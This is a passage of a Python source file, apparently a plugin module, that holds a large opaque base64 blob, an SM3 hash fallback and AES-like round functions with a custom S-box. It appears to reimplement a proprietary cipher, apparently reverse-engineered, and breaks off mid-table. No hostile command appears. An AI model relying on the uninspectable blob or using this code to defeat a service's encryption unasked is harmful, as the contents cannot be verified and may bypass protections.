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'
)


class SM3:
    def __init__(self, data=b""):
        if isinstance(data, str):
            data = data.encode("utf-8")
        self._data = bytearray(data)

    def update(self, data):
        self._data.extend(data)

    def digest(self):
        # Chaquopy/FongMi 环境未必带 cryptography；保留纯 Python SM3 回退。
        if hashes is not None and hasattr(hashes, "SM3"):
            digest = hashes.Hash(hashes.SM3())
            digest.update(bytes(self._data))
            return digest.finalize()
        data = bytes(self._data)
        bit_len = len(data) * 8
        data += b"\x80"
        data += b"\x00" * ((56 - len(data) % 64) % 64)
        data += bit_len.to_bytes(8, "big")
        iv = [0x7380166F, 0x4914B2B9, 0x172442D7, 0xDA8A0600,
              0xA96F30BC, 0x163138AA, 0xE38DEE4D, 0xB0FB0E4E]
        def rol32(v, n):
            return ((v << n) | (v >> (32 - n))) & 0xFFFFFFFF
        for off in range(0, len(data), 64):
            block = data[off:off + 64]
            w = [int.from_bytes(block[i:i + 4], "big") for i in range(0, 64, 4)]
            for j in range(16, 68):
                x = w[j - 16] ^ w[j - 9] ^ rol32(w[j - 3], 15)
                w.append((x ^ rol32(x, 15) ^ rol32(x, 23) ^ rol32(w[j - 13], 7) ^ w[j - 6]) & 0xFFFFFFFF)
            w1 = [w[j] ^ w[j + 4] for j in range(64)]
            a, b, c, d, e, f, g, h = iv
            for j in range(64):
                tj = 0x79CC4519 if j < 16 else 0x7A879D8A
                ss1 = rol32((rol32(a, 12) + e + rol32(tj, j % 32)) & 0xFFFFFFFF, 7)
                ss2 = ss1 ^ rol32(a, 12)
                ff = a ^ b ^ c if j < 16 else (a & b) | (a & c) | (b & c)
                gg = e ^ f ^ g if j < 16 else (e & f) | ((~e) & g)
                tt1 = (ff + d + ss2 + w1[j]) & 0xFFFFFFFF
                tt2 = (gg + h + ss1 + w[j]) & 0xFFFFFFFF
                d, c, b, a = c, rol32(b, 9), a, tt1
                h, g, f, e = g, rol32(f, 19), e, (tt2 ^ rol32(tt2, 9) ^ rol32(tt2, 17)) & 0xFFFFFFFF
            iv = [(x ^ y) & 0xFFFFFFFF for x, y in zip(iv, (a, b, c, d, e, f, g, h))]
        return b"".join(x.to_bytes(4, "big") for x in iv)

xtime = lambda a: (((a << 1) ^ 0x1B) & 0xFF) if (a & 0x80) else (a << 1)

def rol(num, shift):
    shift %= 32
    # Perform the left rotation
    return ((num << shift) | (num >> (32 - shift))) & 0xFFFFFFFF

def rl8(x: int, k: int) -> int:
    n = 8
    s = k & (n - 1)
    return ((x << s) | (x >> (n - s))) & 0xff

def ror32(value, count):
    count %= 32
    low = value << (32 - count)
    value >>= count
    value |= low
    value &= 0xFFFFFFFF
    return value

def ror(value, count):
    count %= 64
    low = value << (64 - count)
    value >>= count
    value |= low
    value &= 0xFFFFFFFFFFFFFFFF
    return value

def get_key_hash(key, rand):
    to_hash = bytearray(68)
    to_hash[:32] = key
    to_hash[32:36] = rand.to_bytes(4, byteorder='little')
    to_hash[36:] = key

    d1 = (rand >> 16) & 0x000000ff
    d2 = (d1 << 11) | (rand >> 24)
    d2 ^= (d1 >> 5) ^ d1
    d2 = ~d2 & 0xffffffff

    return SM3(to_hash).digest(), d2.to_bytes(4, "little")

def split_blocks(message, block_size=16, require_padding=True):
    assert len(message) % block_size == 0 or not require_padding
    return [message[i:i + 16] for i in range(0, len(message), block_size)]

def add_round_key(s, k):
    for i in range(4):
        for j in range(4):
            s[i][j] ^= k[i][j]

def add_round_key_con(s, k, con):
    for i in range(4):
        for j in range(4):
            s[i][j] ^= k[i][con[j]]

def bytes2matrix(text):
    """ Converts a 16-byte array into a 4x4 matrix.  """
    return [list(text[i:i + 4]) for i in range(0, len(text), 4)]

def xor_bytes(a, b):
    """ Returns a new byte array with the elements xor'ed. """
    return bytearray(i ^ j for i, j in zip(a, b))

def matrix2bytes(matrix):
    """ Converts a 4x4 matrix into a 16-byte array.  """
    return bytearray(sum(matrix, []))

def mix_single_column(a, i):
    t = a[0][i] ^ a[1][i] ^ a[2][i] ^ a[3][i]
    u = a[0][i]
    a[0][i] ^= t ^ xtime(a[0][i] ^ a[1][i])
    a[1][i] ^= t ^ xtime(a[1][i] ^ a[2][i])
    a[2][i] ^= t ^ xtime(a[2][i] ^ a[3][i])
    a[3][i] ^= t ^ xtime(a[3][i] ^ u)

def mix_columns(s):
    for i in range(4):
        mix_single_column(s, i)

def inv_mix_columns(s):
    for i in range(0, 4):
        inv_mix_single_column(s, i)

def inv_mix_single_column(a, i):
    u = xtime(xtime(a[0][i] ^ a[2][i]))
    v = xtime(xtime(a[1][i] ^ a[3][i]))
    a[0][i] ^= u
    a[1][i] ^= v
    a[2][i] ^= u
    a[3][i] ^= v

    mix_single_column(a, i)

s_box = b''.join([
    b'\xFA\x7D\x08\x6B\x9C\x59\xB3\x4B\x04\x5F\x39\xD0\x38\x4A\x91\x99',
    b'\x00\x67\xA6\x20\x9F\xF5\x4D\x82\x73\x26\xEE\xDF\x18\x66\x83\x33',
    b'\x80\x03\x19\xFB\xD9\xFE\xAE\xAA\xA9\xB0\x52\xC6\x0B\xF3\x79\x25',
    b'\x4E\x78\xB4\x36\xAC\x5D\x1A\x27\x9E\x88\xDB\xBD\x3C\x63\xEC\x49',
    b'\x15\xC1\x30\x1F\xDC\xB8\x56\xD4\x6C\xCD\xCA\x09\x43\xC8\x35\xA3',
    b'\xEF\x1E\xF4\x96\xD2\xFC\x0E\x72\x7B\x94\x84\xD1\xEA\x45\x5A\x62',
    b'\x02\x3F\xD3\x12\x81\x34\x2B\xDD\x7E\xE6\x28\xF2\xA5\x46\x13\x01',
    b'\x3B\x21\xF6\x61\x37\x29\x2A\x0D\xED\x8C\xAF\xBF\x9D\x5C\xBB\x24',
    b'\x76\x0F\x75\xE4\x53\x89\xE1\x98\x8D\xB1\x9A\x65\x70\x4F\x54\x4C',
    b'\x58\xAB\x6E\x6F\x8B\x23\xC4\x07\x11\x0C\xBA\xCF\xA0\xA4\x8E\xD8',
    b'\x05\x3D\x14\xB2\xDA\x74\xC3\xD7\xE7\xBE\xD6\x7F\xDE\x48\x16\x3E',
    b'\x85\x90\xA1\x55\xB7\x77\x42\x22\xC9\x86\x50\x2E\x17\xF9\x64\x31',
    b'\x2C\x9B\xF1\x6D\x1C\x44\x68\xE3\xE9\xA8\x93\x97\xCB\x32\x57\xEB',
    b'\xE5\x71\x6A\xAD\xC0\xCC\xC7\xC5\xFD\x60\x1D\xA2\x2D\x47\xA7\xE2',
    b'\x51\x69\x5E\x7A\xCE\x0A\x41\xB6\x95\x8F\xF7\xB9\x87\xE0\x3A\x06',
    b'\x10\x8A\xB5\xF8\x5B\xD5\xF0\xBC\x92\xFF\x7C\x2F\xC2\xE8\x1B\x40',
    b'\xEC\x1B\xDA\xBD\xBA\x98\x91\x0C\xB2\x2B\x83\x41\x34\x67\xFB\x0A',
    b'\xD8\x76\xB5\x46\x05\x59\x61\x23\x75\x90\x87\x2A\xE3\x50\x15\x4C',
    b'\xAC\xB1\x79\xEB\xAE\xE5\x95\x47\x04\x68\xF0\x86\x3D\x51\x8B\x0F',
    b'\xCA\x8E\xE4\xB9\x4E\xF2\x12\x82\xBC\x0E\xD5\xF7\xEF\x28\x25\xCF',
    b'\x5B\x5D\xE9\x6A\x55\x02\xE1\x33\xBE\x93\xE7\xF5\xAD\x9D\x3E\x39',
    b'\x24\xA8\xE2\xFA\x17\x57\xD0\x7A\x0D\x08\x30\xD6\xB8\xA3\x8D\xFD',
    b'\x07\x9A\xC4\x1E\x6E\x22\x64\x97\xD2\x1D\xB0\xBF\x45\x66\x3F\x6C',
    b'\xDD\xDB\x27\x80\xA7\x11\xDC\xA6\xC5\x52\xF8\xC0\xB6\xC8\x5C\x00',
    b'\x73\x60\x7B\xA0\x19\x13\xAA\xC9\x35\x48\x4B\xD3\xA4\xCD\x9F\x99',
    b'\xF3\x10\x44\x40\x54\x7E\x29\xF4\x06\x1F\xA2\xAB\xA1\x2F\x3C\xF6',
    b'\xAF\x85\x62\x36\x21\x7F\x5E\xDF\x20\x1A\xB3\xB4\xE6\xFF\x72\x84',
    b'\x8F\x65\x26\x94\x5A\x77\xEA\x43\x78\xC7\x4A\xCC\x2C\x14\x6B\xC6',
    b'\xE8\x74\x53\xFC\xD4\x1C\xCE\x31\x70\x03\x18\x8C\x96\x38\x32\x89',
    b'\xF1\x3A\x5F\xD7\xF9\xA9\x69\xB7\x63\x37\x58\xC2\x3B\xC3\x71\xCB',
    b'\x9E\x92\x01\x8A\x0B\x4D\x88\x9B\xBB\x4F\x6D\x6F\xE0\xFE\xA5\x49',
    b'\xDE\x56\x16\x09\xED\x9C\xC1\x2D\xEE\x81\x7D\xD9\x7C\xD1\x2E\x42',
    b'\x5B\x4D\xC1\xA6\x5D\xEA\x44\xFD\x45\x4E\x1B\xA1\x3F\xD1\x89\xE1',
    b'\x7D\x2F\xAA\xDB\xAB\xAD\x59\xCB\xB1\xCE\x9A\x28\xC9\xE0\xF6\x70',
    b'\x39\x4A\xD7\xFF\x30\xF5\xDD\xBC\x57\x3B\x11\x8D\xB2\xEE\x00\xB6',
    b'\xE6\x1A\x5A\x7C\xF9\xDE\xC4\xCD\x2E\x80\xBB\xB9\x4C\xA5\x9F\x84',
    b'\x08\xC6\x6F\x42\x6C\xF0\x27\xE7\x8B\x3A\x9C\x51\xFB\x67\x21\x75',
    b'\x41\x31\xA7\xCA\x20\x43\x2A\xB7\xBF\xD9\x7A\xF2\xB5\xF8\x8C\x2C',
    b'\x23\x83\x4F\x8F\x60\xA0\x04\x13\x37\x14\xE3\x01\xC5\x63\x66\x5C',
    b'\x74\x81\xDF\x58\xBD\x68\x90\x3D\xD2\xB3\x34\xF4\x19\x93\x32\x29',
    b'\xD6\x49\xAE\x0D\x4B\xD8\x07\x9E\xAC\x1E\x2D\x0B\x40\xB8\x72\xBA',
    b'\x76\x10\x71\xA8\xE4\x56\x1D\x48\xFE\xE5\xC2\x47\x91\xDA\x87\x26',
    b'\x9D\x1F\x88\x6B\xC0\x98\xBE\x25\x09\x97\x33\xA3\x85\x16\x5E\x7F',
